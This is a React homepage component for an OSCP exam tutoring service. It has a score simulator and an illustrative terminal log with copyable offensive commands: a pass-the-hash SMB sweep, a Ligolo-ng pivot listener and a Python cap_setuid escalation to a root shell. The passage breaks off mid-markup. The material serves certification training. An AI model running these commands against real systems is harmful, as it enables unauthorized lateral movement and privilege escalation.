import { useState } from 'react';
import { Link } from 'react-router-dom';
import {
  AlertTriangle,
  ArrowRight,
  Calendar,
  Check,
  CheckCircle2,
  Clock,
  Code2,
  Copy,
  Crosshair,
  FileText,
  Layers,
  Network,
  Play,
  Server,
  ShieldCheck,
  Target,
  Terminal,
  Users,
} from 'lucide-react';
import {
  CURRICULUM_PHASES,
  MENTORS,
  SAMPLE_OUTCOMES,
  TUTORING_PACKAGES,
} from '../data/siteData';

interface LedgerState {
  adChain: boolean;
  host1User: boolean;
  host1Root: boolean;
  host2User: boolean;
  host2Root: boolean;
  host3User: boolean;
  host3Root: boolean;
}

interface PairingScenario {
  id: 'ad-pivot' | 'linux-pe';
  label: string;
  mentor: string;
  timestamp: string;
  copyCommand: string;
  lines: Array<{
    prefix: string;
    text: string;
    highlight?: 'warning' | 'success';
  }>;
  interventionNote: string;
}

const PAIRING_SCENARIOS: PairingScenario[] = [
  {
    id: 'ad-pivot',
    label: 'AD Pivot Recovery · Devon',
    mentor: 'Devon Park (UTC-5)',
    timestamp: 'MIN 34:10 · KALI-VM-01',
    copyCommand:
      './proxy -selfcert -laddr 0.0.0.0:11601 && nxc smb 172.16.40.0/24 -u svc_backup -H $NTLM --shares',
    lines: [
      {
        prefix: '$',
        text: 'proxychains4 nxc smb 172.16.40.10 -u j.miller -p Winter2025!',
      },
      {
        prefix: '!',
        text: '[ERR] SOCKS5 timeout after 42s — dead tunnel on MS01:1080',
      },
      {
        prefix: '>',
        text: '[DEVON // 35-MIN KILL SWITCH] Stop debugging proxychains. Drop Ligolo agent now.',
        highlight: 'warning',
      },
      {
        prefix: '$',
        text: './proxy -selfcert -laddr 0.0.0.0:11601  # ip route add 172.16.40.0/24 dev ligolo',
      },
      {
        prefix: '$',
        text: 'nxc smb 172.16.40.0/24 -u svc_backup -H 8846f7eaee8fb117ad06bdd830b7586c --shares',
      },
      {
        prefix: '+',
        text: 'SMB 172.16.40.10:445 DC01  [+] CORP\\svc_backup (Pwn3d!) -> 40-PT AD PATH OPEN',
        highlight: 'success',
      },
    ],
    interventionNote:
      'Instead of letting a student lose 3 hours to slow SOCKS timeouts, Devon enforces a 90-second Ligolo-ng route rebuild from muscle memory.',
  },
  {
    id: 'linux-pe',
    label: 'Linux PrivEsc Triage · Tomas',
    mentor: 'Tomas Herrera (UTC+1)',
    timestamp: 'MIN 51:20 · KALI-VM-02',
    copyCommand:
      'getcap -r / 2>/dev/null; sudo -l; find / -perm -4000 -type f 2>/dev/null',
    lines: [
      {
        prefix: '$',
        text: './linpeas.sh | tee /tmp/out.txt   # 4,180 lines scrolling...',
      },
      {
        prefix: '>',
        text: '[TOMAS // HYPOTHESIS CHECK] Close LinPEAS. Run the 8-command manual triage first.',
        highlight: 'warning',
      },
      {
        prefix: '$',
        text: 'getcap -r / 2>/dev/null; sudo -l; find / -perm -4000 -type f 2>/dev/null',
      },
      {
        prefix: ' ',
        text: '/usr/bin/python3.11 cap_setuid=ep',
      },
      {
        prefix: '$',
        text: "/usr/bin/python3.11 -c 'import os; os.setuid(0); os.system(\"/bin/bash -p\")'",
      },
      {
        prefix: '#',
        text: 'ip a && whoami && hostname && cat /root/proof.txt  # single-frame report proof',
        highlight: 'success',
      },
    ],
    interventionNote:
      'Tomas trains candidates to spot high-signal Linux capabilities and cron paths in under 4 minutes before ever opening an automated scanner.',
  },
];

const HERO_TITLE_WORDS = ['Pass', 'OSCP', 'On', 'The', 'Live', 'Shell.'];

export function HomePage() {
  const [ledger, setLedger] = useState<LedgerState>({
    adChain: true,
    host1User: true,
    host1Root: true,
    host2User: false,
    host2Root: false,
    host3User: false,
    host3Root: false,
  });

  const [activeScenarioId, setActiveScenarioId] = useState<'ad-pivot' | 'linux-pe'>('ad-pivot');
  const [copiedId, setCopiedId] = useState<string | null>(null);

  const totalPoints =
    (ledger.adChain ? 40 : 0) +
    (ledger.host1User ? 10 : 0) +
    (ledger.host1Root ? 10 : 0) +
    (ledger.host2User ? 10 : 0) +
    (ledger.host2Root ? 10 : 0) +
    (ledger.host3User ? 10 : 0) +
    (ledger.host3Root ? 10 : 0);

  const isPassing = totalPoints >= 70;
  const pointsNeeded = Math.max(0, 70 - totalPoints);

  const activeScenario =
    PAIRING_SCENARIOS.find((scenario) => scenario.id === activeScenarioId) ?? PAIRING_SCENARIOS[0];

  const toggleLedgerKey = (key: keyof LedgerState) => {
    setLedger((prev) => ({
      ...prev,
      [key]: !prev[key],
    }));
  };

  const applyPreset = (preset: 'wall60' | 'pass70' | 'sweep100' | 'reset') => {
    if (preset === 'wall60') {
      setLedger({
        adChain: true,
        host1User: true,
        host1Root: true,
        host2User: false,
        host2Root: false,
        host3User: false,
        host3Root: false,
      });
      return;
    }
    if (preset === 'pass70') {
      setLedger({
        adChain: true,
        host1User: true,
        host1Root: true,
        host2User: true,
        host2Root: false,
        host3User: false,
        host3Root: false,
      });
      return;
    }
    if (preset === 'sweep100') {
      setLedger({
        adChain: true,
        host1User: true,
        host1Root: true,
        host2User: true,
        host2Root: true,
        host3User: true,
        host3Root: true,
      });
      return;
    }
    setLedger({
      adChain: false,
      host1User: false,
      host1Root: false,
      host2User: false,
      host2Root: false,
      host3User: false,
      host3Root: false,
    });
  };

  const handleCopyCommand = async (scenario: PairingScenario) => {
    try {
      await navigator.clipboard.writeText(scenario.copyCommand);
      setCopiedId(scenario.id);
      window.setTimeout(() => {
        setCopiedId((current) => (current === scenario.id ? null : current));
      }, 2000);
    } catch {
      setCopiedId(scenario.id);
      window.setTimeout(() => {
        setCopiedId((current) => (current === scenario.id ? null : current));
      }, 2000);
    }
  };

  const getLedgerDiagnosis = () => {
    if (isPassing) {
      return 'Pass floor reached. Lock in single-frame IP + whoami + proof.txt screenshots on every host and generate the Markdown-to-PDF exam report with 4 hours to spare.';
    }
    if (!ledger.adChain) {
      return 'Without the 40-point Active Directory set, you cannot reach 70 points on standalone hosts alone (max 60 pts). Module 04 builds your repeatable AD pivot chain first.';
    }
    if (totalPoints === 60) {
      return 'The classic 60-point OSCP plateau. One clean foothold or privilege escalation separates a retake from passing—our live pairing drills eliminate the rabbit holes that stall hour 14.';
    }
    return `You need ${pointsNeeded} more points to clear the 70-point OSCP pass floor. Toggle the Active Directory chain or standalone host proofs to test viable exam paths.`;
  };

  return (
    <div className="bg-base-100 text-base-content">
      {/* Band 1: Asymmetric 12-Column Retro Computing Hero */}
      <section className="relative overflow-x-clip border-b border-base-300 bg-base-100">
        <div
          aria-hidden="true"
          className="pointer-events-none absolute inset-0 bg-[radial-gradient(currentColor_1px,transparent_1px)] bg-[length:24px_24px] text-base-content opacity-[0.06]"
        />

        <div className="relative mx-auto max-w-7xl px-4 py-10 sm:px-6 lg:py-16">
          <div className="grid grid-cols-1 items-start gap-8 lg:grid-cols-12 lg:gap-10">
            {/* Left 7 Columns: Core Statement & Primary Decision */}
            <div className="space-y-6 lg:col-span-7">
              <h1 className="font-display text-3xl leading-tight tracking-tight text-base-content sm:text-4xl lg:text-5xl">
                {HERO_TITLE_WORDS.map((word, index) => (
                  <span
                    key={word}
                    className="mr-3 inline-block overflow-hidden align-bottom transition-opacity duration-300 last:mr-0 motion-reduce:transition-none"
                  >
                    <span className={index === 1 ? 'text-primary' : undefined}>{word}</span>
                  </span>
                ))}
              </h1>

              <div className="flex flex-wrap items-center gap-x-4 gap-y-2 border-y border-base-300 bg-base-200/80 px-3.5 py-2.5 font-mono text-xs">
                <span className="inline-flex items-center gap-2 text-base-content">
                  <span className="status status-success status-sm" aria-hidden="true" />
                  <span>1-ON-1 OSCP TUTORING · DEVON PARK &amp; TOMAS HERRERA</span>
                </span>
                <span className="badge badge-ghost badge-sm font-mono tabular-nums">
                  NO SLIDES · LIVE KALI PAIRING
                </span>
              </div>

              <p className="max-w-2xl text-base leading-relaxed text-base-content/85 sm:text-lg">
                Most candidates fail OSCP at 50 or 60 points because a broken Active Directory
                tunnel or a 4-hour web rabbit hole burns their 24-hour clock. We are two friends who
                passed the exam and now sit beside your terminal over live screen share—drilling
                Ligolo-ng pivoting, manual privilege escalation, and audit-proof reporting until 70+
                points is repeatable.
              </p>

              <div className="flex flex-wrap items-center gap-3 pt-1">
                <Link to="/book" className="btn btn-primary font-mono">
                  <Calendar className="size-4" aria-hidden="true" />
                  <span>Book Free 20-Min Diagnostic</span>
                  <ArrowRight className="size-4" aria-hidden="true" />
                </Link>
                <Link to="/curriculum" className="btn btn-outline font-mono">
                  <Layers className="size-4" aria-hidden="true" />
                  <span>Inspect 5-Phase Syllabus</span>
                </Link>
              </div>

              <div className="flex flex-wrap items-center gap-x-6 gap-y-2 pt-1 font-mono text-xs text-base-content/75">
                <span className="inline-flex items-center gap-1.5">
                  <Terminal className="size-3.5 text-secondary" aria-hidden="true" />
                  <span>Prereq: Kali Linux VM + PG Practice or HTB</span>
                </span>
                <span className="inline-flex items-center gap-1.5">
                  <ShieldCheck className="size-3.5 text-secondary" aria-hidden="true" />
                  <span>Zero payment required before diagnostic call</span>
                </span>
              </div>
            </div>

            {/* Right 5 Columns: Molded Workstation Frame with Single Verified Hero Photo */}
            <div className="lg:col-span-5">
              <div className="border border-base-300 bg-base-200">
                <div className="flex items-center justify-between border-b border-base-300 bg-neutral px-3.5 py-2 font-mono text-xs text-neutral-content">
                  <span className="inline-flex items-center gap-2">
                    <Server className="size-3.5 text-secondary" aria-hidden="true" />
                    <span>WORKSTATION // BENCH-01</span>
                  </span>
                  <span className="tabular-nums text-neutral-content/75">23H 45M WINDOW</span>
                </div>

                <div className="aspect-[16/10] w-full overflow-hidden bg-neutral">
                  <img
                    src="/images/workstation-dual.jpg"
                    width={1200}
                    height={750}
                    alt="Dual-monitor coding workstation displaying terminal windows beside a mechanical keyboard and digital desk clock"
                    className="h-full w-full object-cover object-center"
                  />
                </div>

                <div className="grid grid-cols-2 divide-x divide-base-300 border-t border-base-300 bg-base-200 font-mono text-xs">
                  <div className="p-3">
                    <div className="text-base-content/65">DEVON · AD / WIN</div>
                    <div className="mt-0.5 font-semibold tabular-nums text-base-content">
                      80 / 100 PTS · 14h 20m
                    </div>
                  </div>
                  <div className="p-3">
                    <div className="text-base-content/65">TOMAS · WEB / LINUX</div>
                    <div className="mt-0.5 font-semibold tabular-nums text-base-content">
                      90 / 100 PTS · 16h 05m
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* Standalone Stats Strip (Outside Any Card) */}
          <div className="mt-10">
            <div className="stats stats-vertical w-full border border-base-300 bg-base-200 md:stats-horizontal">
              <div className="stat">
                <div className="stat-figure text-secondary">
                  <Target className="size-5" aria-hidden="true" />
                </div>
                <div className="stat-title font-mono text-xs">OSCP PASS FLOOR</div>
                <div className="stat-value font-display text-2xl tabular-nums">70 / 100</div>
                <div className="stat-desc font-mono text-xs">40-pt AD chain + 3 standalones</div>
              </div>

              <div className="stat">
                <div className="stat-figure text-secondary">
                  <Clock className="size-5" aria-hidden="true" />
                </div>
                <div className="stat-title font-mono text-xs">SESSION FORMAT</div>
                <div className="stat-value font-display text-2xl tabular-nums">90 MIN</div>
                <div className="stat-desc font-mono text-xs">Live terminal screen-share</div>
              </div>

              <div className="stat">
                <div className="stat-figure text-secondary">
                  <Users className="size-5" aria-hidden="true" />
                </div>
                <div className="stat-title font-mono text-xs">MENTOR COVERAGE</div>
                <div className="stat-value font-display text-2xl tabular-nums">2 ZONES</div>
                <div className="stat-desc font-mono text-xs">UTC-5 US East &amp; UTC+1 Europe</div>
              </div>

              <div className="stat">
                <div className="stat-figure text-secondary">
                  <FileText className="size-5" aria-hidden="true" />
                </div>
                <div className="stat-title font-mono text-xs">TUITION RANGE</div>
                <div className="stat-value font-display text-2xl tabular-nums">$85–$890</div>
                <div className="stat-desc font-mono text-xs">Single bench or 4/8-week sprint</div>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Band 2: Interactive Signature Element — OSCP 70-Point Exam Score Ledger */}
      <section className="border-b border-base-300 bg-base-200/40">
        <div className="mx-auto max-w-7xl px-4 py-14 sm:px-6 lg:py-16">
          <div className="grid grid-cols-1 gap-8 lg:grid-cols-12">
            {/* Left 5 Columns: Live Readout, Progress Bar & Mentor Verdict */}
            <div className="space-y-5 lg:col-span-5">
              <div className="space-y-2">
                <h2 className="font-display text-2xl leading-snug tracking-tight text-base-content sm:text-3xl">
                  OSCP 70-Point Exam Score Ledger
                </h2>
                <div className="flex flex-wrap items-center gap-2">
                  <span className="badge badge-outline badge-sm font-mono">
                    INTERACTIVE SIMULATOR
                  </span>
                  <span className="font-mono text-xs text-base-content/70">
                    Toggle proofs to test real pass combinations
                  </span>
                </div>
              </div>

              <p className="text-sm leading-relaxed text-base-content/80">
                The OSCP exam awards 40 points for the Active Directory set and 20 points per
                standalone machine (10 foothold + 10 privilege escalation). Use this live ledger to
                see why stalling at 60 points happens—and which module closes your gap fastest.
              </p>

              {/* Live Score Console */}
              <div className="border border-base-300 bg-base-100 p-5">
                <div className="flex flex-wrap items-baseline justify-between gap-2">
                  <div
                    className={
                      isPassing
                        ? 'font-display text-3xl tabular-nums text-success sm:text-4xl'
                        : 'font-display text-3xl tabular-nums text-base-content sm:text-4xl'
                    }
                  >
                    {totalPoints} / 100 PTS
                  </div>
                  <span
                    className={
                      isPassing
                        ? 'badge badge-success badge-sm font-mono'
                        : 'badge badge-warning badge-sm font-mono'
                    }
                  >
                    {isPassing ? 'PASS READY' : `NEED ${pointsNeeded} PTS`}
                  </span>
                </div>

                <div className="mt-3 flex items-center gap-2 font-mono text-xs">
                  <span
                    className={
                      isPassing ? 'status status-success status-sm' : 'status status-warning status-sm'
                    }
                    aria-hidden="true"
                  />
                  <span className={isPassing ? 'text-success' : 'text-base-content/80'}>
                    {isPassing
                      ? '70-POINT PASS FLOOR CLEARED'
                      : 'BELOW 70-POINT EXAM PASS THRESHOLD'}
                  </span>
                </div>

                <div className="mt-4 space-y-1.5">
                  <progress
                    className={isPassing ? 'progress progress-success w-full' : 'progress w-full'}
                    value={totalPoints}
                    max={100}
                    aria-label="OSCP exam points progress out of 100"
                  />
                  <div className="flex justify-between font-mono text-xs tabular-nums text-base-content/65">
                    <span>0 PTS</span>
                    <span className="font-semibold text-base-content">70 PTS PASS</span>
                    <span>100 PTS</span>
                  </div>
                </div>

                <div className="divider my-4 font-mono text-xs text-base-content/60">
                  LOAD EXAM SCENARIO
                </div>

                <div className="flex flex-wrap gap-2">
                  <button
                    type="button"
                    className="btn btn-xs btn-outline font-mono"
                    onClick={() => applyPreset('wall60')}
                  >
                    60-Pt Plateau
                  </button>
                  <button
                    type="button"
                    className="btn btn-xs btn-outline font-mono"
                    onClick={() => applyPreset('pass70')}
                  >
                    70-Pt Minimum Pass
                  </button>
                  <button
                    type="button"
                    className="btn btn-xs btn-outline font-mono"
                    onClick={() => applyPreset('sweep100')}
                  >
                    100-Pt Full Clear
                  </button>
                  <button
                    type="button"
                    className="btn btn-xs btn-ghost font-mono"
                    onClick={() => applyPreset('reset')}
                  >
                    Reset
                  </button>
                </div>
              </div>

              <div
                role="alert"
                className={
                  isPassing ? 'alert alert-soft alert-success' : 'alert alert-soft alert-warning'
                }
              >
                {isPassing ? (
                  <CheckCircle2 className="size-4 shrink-0" aria-hidden="true" />
                ) : (
                  <AlertTriangle className="size-4 shrink-0" aria-hidden="true" />
                )}
                <div className="text-xs leading-relaxed">
                  <p className="font-mono font-semibold uppercase">
                    {isPassing ? 'Verdict: Exam Report QA Required' : 'Verdict: Blocker Detected'}
                  </p>
                  <p className="mt-1">{getLedgerDiagnosis()}</p>
                </div>
              </div>
            </div>

            {/* Right 7 Columns: Toggleable Exam Host Proof Matrix */}
            <div className="lg:col-span-7">
              <div className="border border-base-300 bg-base-100">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-base-300 bg-neutral px-4 py-2.5 font-mono text-xs text-neutral-content">
                  <span className="inline-flex items-center gap-2">
                    <Network className="size-3.5 text-secondary" aria-hidden="true" />
                    <span>EXAM NETWORK PROOF MATRIX</span>
                  </span>
                  <span className="tabular-nums text-neutral-content/75">
                    TOGGLE CHECKBOXES TO RECALCULATE
                  </span>
                </div>

                <div className="divide-y divide-base-300">
                  {/* Active Directory 40-Pt Chain */}
                  <div className="p-4 sm:p-5">
                    <div className="flex flex-col justify-between gap-4 sm:flex-row sm:items-start">
                      <div className="space-y-1">
                        <div className="flex flex-wrap items-center gap-2">
                          <h3 className="font-mono text-sm font-semibold text-base-content">
                            Active Directory Set (MS01 → MS02 → DC01)
                          </h3>
                          <span className="badge badge-sm badge-ghost font-mono tabular-nums">
                            40 PTS
                          </span>
                        </div>
                        <p className="text-xs leading-relaxed text-base-content/75">
                          Requires full lateral pivot chain from initial foothold through internal
                          subnet routing to Domain Administrator proof.txt on DC01.
                        </p>
                      </div>
                      <label className="flex shrink-0 cursor-pointer items-center gap-3 border border-base-300 bg-base-200 px-3.5 py-2.5 font-mono text-xs transition-colors hover:border-base-content/50">
                        <input
                          type="checkbox"
                          className="checkbox checkbox-sm"
                          checked={ledger.adChain}
                          onChange={() => toggleLedgerKey('adChain')}
                        />
                        <span className="tabular-nums">
                          {ledger.adChain ? 'COMPROMISED (+40)' : 'LOCKED (0/40)'}
                        </span>
                      </label>
                    </div>
                  </div>

                  {/* Standalone Host 01 */}
                  <div className="p-4 sm:p-5">
                    <div className="flex flex-col justify-between gap-3 sm:flex-row sm:items-center">
                      <div className="space-y-1">
                        <div className="flex flex-wrap items-center gap-2">
                          <h3 className="font-mono text-sm font-semibold text-base-content">
                            Standalone Host 01 · Linux Web &amp; Capabilities
                          </h3>
                          <span className="badge badge-sm badge-ghost font-mono tabular-nums">
                            {(ledger.host1User ? 10 : 0) + (ledger.host1Root ? 10 : 0)} / 20 PTS
                          </span>
                        </div>
                        <p className="text-xs text-base-content/70">
                          Web foothold via modified Exploit-DB script + Linux PrivEsc to root.
                        </p>
                      </div>
                      <div className="flex flex-wrap gap-2">
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host1User}
                            onChange={() => toggleLedgerKey('host1User')}
                          />
                          <span className="tabular-nums">local.txt (+10)</span>
                        </label>
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host1Root}
                            onChange={() => toggleLedgerKey('host1Root')}
                          />
                          <span className="tabular-nums">proof.txt (+10)</span>
                        </label>
                      </div>
                    </div>
                  </div>

                  {/* Standalone Host 02 */}
                  <div className="p-4 sm:p-5">
                    <div className="flex flex-col justify-between gap-3 sm:flex-row sm:items-center">
                      <div className="space-y-1">
                        <div className="flex flex-wrap items-center gap-2">
                          <h3 className="font-mono text-sm font-semibold text-base-content">
                            Standalone Host 02 · Windows Service &amp; Token Abuse
                          </h3>
                          <span className="badge badge-sm badge-ghost font-mono tabular-nums">
                            {(ledger.host2User ? 10 : 0) + (ledger.host2Root ? 10 : 0)} / 20 PTS
                          </span>
                        </div>
                        <p className="text-xs text-base-content/70">
                          Initial shell on Windows service port + SeImpersonate / binary hijack to
                          SYSTEM.
                        </p>
                      </div>
                      <div className="flex flex-wrap gap-2">
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host2User}
                            onChange={() => toggleLedgerKey('host2User')}
                          />
                          <span className="tabular-nums">local.txt (+10)</span>
                        </label>
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host2Root}
                            onChange={() => toggleLedgerKey('host2Root')}
                          />
                          <span className="tabular-nums">proof.txt (+10)</span>
                        </label>
                      </div>
                    </div>
                  </div>

                  {/* Standalone Host 03 */}
                  <div className="p-4 sm:p-5">
                    <div className="flex flex-col justify-between gap-3 sm:flex-row sm:items-center">
                      <div className="space-y-1">
                        <div className="flex flex-wrap items-center gap-2">
                          <h3 className="font-mono text-sm font-semibold text-base-content">
                            Standalone Host 03 · Hardened Multi-Stage Host
                          </h3>
                          <span className="badge badge-sm badge-ghost font-mono tabular-nums">
                            {(ledger.host3User ? 10 : 0) + (ledger.host3Root ? 10 : 0)} / 20 PTS
                          </span>
                        </div>
                        <p className="text-xs text-base-content/70">
                          High-noise port surface requiring disciplined fuzzing and local port
                          forwarding.
                        </p>
                      </div>
                      <div className="flex flex-wrap gap-2">
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host3User}
                            onChange={() => toggleLedgerKey('host3User')}
                          />
                          <span className="tabular-nums">local.txt (+10)</span>
                        </label>
                        <label className="flex cursor-pointer items-center gap-2 border border-base-300 bg-base-200 px-3 py-2 font-mono text-xs transition-colors hover:border-base-content/50">
                          <input
                            type="checkbox"
                            className="checkbox checkbox-sm"
                            checked={ledger.host3Root}
                            onChange={() => toggleLedgerKey('host3Root')}
                          />
                          <span className="tabular-nums">proof.txt (+10)</span>
                        </label>
                      </div>
                    </div>
                  </div>
                </div>

                <div className="flex flex-wrap items-center justify-between gap-3 border-t border-base-300 bg-base-200 px-4 py-3 font-mono text-xs">
                  <span className="text-base-content/75">
                    Want a custom score path mapped to your current lab stats?
                  </span>
                  <Link to="/book" className="link link-hover inline-flex items-center gap-1.5 text-secondary">
                    <span>Map your 70-pt route on a free call</span>
                    <ArrowRight className="size-3.5" aria-hidden="true" />
                  </Link>
                </div>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Band 3: Live Pairing Terminal Preview + 90-Minute Session Protocol */}
      <section className="border-b border-base-300 bg-base-100">
        <div className="mx-auto max-w-7xl px-4 py-14 sm:px-6 lg:py-16">
          <div className="grid grid-cols-1 gap-8 lg:grid-cols-12">
            {/* Left 7 Columns: Real Pairing Transcript in mockup-code */}
            <div className="space-y-5 lg:col-span-7">
              <div className="flex flex-col justify-between gap-3 sm:flex-row sm:items-end">
                <div className="space-y-1.5">
                  <h2 className="font-display text-2xl leading-snug tracking-tight text-base-content sm:text-3xl">
                    Live Pairing Terminal Preview
                  </h2>
                  <div className="flex flex-wrap items-center gap-2 font-mono text-xs text-base-content/70">
                    <span className="badge badge-outline badge-sm font-mono">
                      ILLUSTRATIVE SESSION LOG
                    </span>
                    <span>Real screen-share interventions, zero spoilers</span>
                  </div>
                </div>

                <div
                  role="tablist"
                  aria-label="Pairing session terminal examples"
                  className="tabs tabs-box border border-base-300 bg-base-200 p-1 font-mono text-xs"
                >
                  {PAIRING_SCENARIOS.map((scenario) => (
                    <button
                      key={scenario.id}
                      type="button"
                      role="tab"
                      aria-selected={activeScenario.id === scenario.id}
                      className={
                        activeScenario.id === scenario.id ? 'tab tab-active' : 'tab'
                      }
                      onClick={() => setActiveScenarioId(scenario.id)}
                    >
                      {scenario.id === 'ad-pivot' ? 'AD Pivot' : 'Linux PE'}
                    </button>
                  ))}
                </div>
              </div>

              <div className="border border-base-300 bg-neutral text-neutral-content">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-base-300/70 px-4 py-2.5 font-mono text-xs">
                  <div className="flex items-center gap-2.5">
                    <Code2 className="size-3.5 text-secondary" aria-hidden="true" />
                    <span>{activeScenario.label}</span>
                    <span className="hidden text-neutral-content/60 sm:inline">
                      · {activeScenario.timestamp}
                    </span>
                  </div>
                  <button
                    type="button"
                    className="btn btn-xs btn-ghost font-mono text-neutral-content"
                    onClick={() => handleCopyCommand(activeScenario)}
                  >
                    {copiedId === activeScenario.id ? (
                      <>
                        <Check className="size-3.5 text-success" aria-hidden="true" />
                        <span>Copied Cmd</span>
                      </>
                    ) : (
                      <>
                        <Copy className="size-3.5" aria-hidden="true" />
                        <span>Copy Cmd</span>
                      </>
                    )}
                  </button>
                </div>

                <div className="mockup-code w-full bg-neutral text-neutral-content text-xs sm:text-sm">
                  {activeScenario.lines.map((line, index) => (
                    <pre
                      key={`${activeScenario.id}-${index}`}
                      data-prefix={line.prefix}
                      className={
                        line.highlight === 'warning'
                          ? 'bg-warning text-warning-content'
                          : line.highlight === 'success'
                            ? 'bg-success text-success-content'
                            : undefined
                      }
                    >
                      <code>{line.text}</code>
                    </pre>
                  ))}
                </div>

                <div className="border-t border-base-300/70 bg-base-200 px-4 py-3 text-xs leading-relaxed text-base-content/85">
                  <span className="font-mono font-semibold text-secondary">
                    MENTOR INTERVENTION RULE:
                  </span>{' '}
                  {activeScenario.interventionNote}
                </div>
              </div>
            </div>

            {/* Right 5 Columns: How Our 90-Minute No-Lecture Sessions Run */}
            <div className="space-y-5 lg:col-span-5">
              <div className="space-y-1.5">
                <h2 className="font-display text-xl leading-snug tracking-tight text-base-content sm:text-2xl">
                  How Every 90-Minute Bench Runs
                </h2>
                <p className="font-mono text-xs text-base-content/70">
                  NO SLIDE DECKS · YOU DRIVE THE KEYBOARD
                </p>
              </div>

              <div className="divide-y divide-base-300 border border-base-300 bg-base-200">
                <div className="p-4">
                  <div className="flex items-center justify-between gap-2 font-mono text-xs">
                    <span className="inline-flex items-center gap-2 font-semibold text-base-content">
                      <Play className="size-3.5 text-secondary" aria-hidden="true" />
                      <span>01 · LIVE RECON AUDIT</span>
                    </span>
                    <span className="tabular-nums text-base-content/65">00–15 MIN</span>
                  </div>
                  <p className="mt-2 text-sm leading-relaxed text-base-content/80">
                    You share your Kali desktop on a fresh Proving Grounds or HTB machine. We watch
                    your port triage, Obsidian note structure, and initial hypothesis list.
                  </p>
                </div>

                <div className="p-4">
                  <div className="flex items-center justify-between gap-2 font-mono text-xs">
                    <span className="inline-flex items-center gap-2 font-semibold text-base-content">
                      <Crosshair className="size-3.5 text-secondary" aria-hidden="true" />
                      <span>02 · RABBIT-HOLE KILL SWITCH</span>
                    </span>
                    <span className="tabular-nums text-base-content/65">15–70 MIN</span>
                  </div>
                  <p className="mt-2 text-sm leading-relaxed text-base-content/80">
                    When you hit a wall, we never hand you the exploit. We enforce a 35-minute reset
                    rule and guide you to verify what your last command actually ruled out.
                  </p>
                </div>

                <div className="p-4">
                  <div className="flex items-center justify-between gap-2 font-mono text-xs">
                    <span className="inline-flex items-center gap-2 font-semibold text-base-content">
                      <FileText className="size-3.5 text-secondary" aria-hidden="true" />
                      <span>03 · GAP LOG &amp; PROOF QA</span>
                    </span>
                    <span className="tabular-nums text-base-content/65">70–90 MIN</span>
                  </div>
                  <p className="mt-2 text-sm leading-relaxed text-base-content/80">
                    Every call ends with a written command diff, 3 matched solo drills for the week,
                    and verification of your single-frame proof screenshots.
                  </p>
                </div>
              </div>

              <div className="flex flex-wrap items-center justify-between gap-3 border border-base-300 bg-base-200 px-4 py-3 font-mono text-xs">
                <span className="text-base-content/80">
                  Keyboard tip: keep <kbd className="kbd kbd-xs">Ctrl</kbd> +{' '}
                  <kbd className="kbd kbd-xs">Z</kbd> ready for PTY upgrades
                </span>
                <Link to="/curriculum" className="link link-hover text-secondary">
                  View all 5 modules →
                </Link>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Band 4: 5-Phase Syllabus Progression Strip */}
      <section className="border-b border-base-300 bg-base-200/35">
        <div className="mx-auto max-w-7xl px-4 py-12 sm:px-6">
          <div className="flex flex-col justify-between gap-4 sm:flex-row sm:items-end">
            <div className="space-y-1">
              <h2 className="font-display text-xl tracking-tight text-base-content sm:text-2xl">
                Five-Phase Exam Readiness Track
              </h2>
              <p className="text-sm text-base-content/75">
                Start at Module 01 or jump directly into Active Directory pivoting and mock exams.
              </p>
            </div>
            <Link to="/curriculum" className="btn btn-sm btn-outline font-mono">
              <Layers className="size-3.5" aria-hidden="true" />
              <span>Open Full Command Sheets</span>
            </Link>
          </div>

          <div className="mt-8 overflow-x-auto pb-2">
            <ul className="steps steps-vertical w-full font-mono text-xs lg:steps-horizontal">
              {CURRICULUM_PHASES.map((phase, idx) => (
                <li
                  key={phase.id}
                  data-content={`0${idx + 1}`}
                  className={idx === 3 ? 'step step-secondary' : 'step step-neutral'}
                >
                  <div className="mt-1 space-y-0.5 text-left lg:text-center">
                    <div className="font-semibold text-base-content">{phase.code}</div>
                    <div className="max-w-48 text-base-content/80">{phase.title}</div>
                    <div className="tabular-nums text-base-content/60">{phase.examWeight}</div>
                  </div>
                </li>
              ))}
            </ul>
          </div>
        </div>
      </section>

      {/* Band 5: Dual-Mentor Split (Devon Park & Tomas Herrera) */}
      <section className="border-b border-base-300 bg-base-100">
        <div className="mx-auto max-w-7xl px-4 py-14 sm:px-6 lg:py-16">
          <div className="flex flex-col justify-between gap-4 sm:flex-row sm:items-end">
            <div className="space-y-1.5">
              <h2 className="font-display text-2xl leading-snug tracking-tight text-base-content sm:text-3xl">
                Two Friends, Opposite Exam Strengths
              </h2>
              <p className="max-w-2xl text-sm leading-relaxed text-base-content/80">
                No rotating TA roster. You pair directly with Devon Park (Active Directory &amp;
                Windows internals) and Tomas Herrera (web footholds, Linux privilege escalation, and
                Markdown-to-PDF reporting).
              </p>
            </div>
            <Link to="/mentors" className="btn btn-sm btn-outline font-mono">
              <Users className="size-3.5" aria-hidden="true" />
              <span>Read Full Mentor Stories</span>
            </Link>
          </div>

          <div className="mt-8 grid grid-cols-1 gap-6 lg:grid-cols-2">
            {MENTORS.map((mentor) => (
              <article
                key={mentor.id}
                className="card card-border border-base-300 bg-base-200"
              >
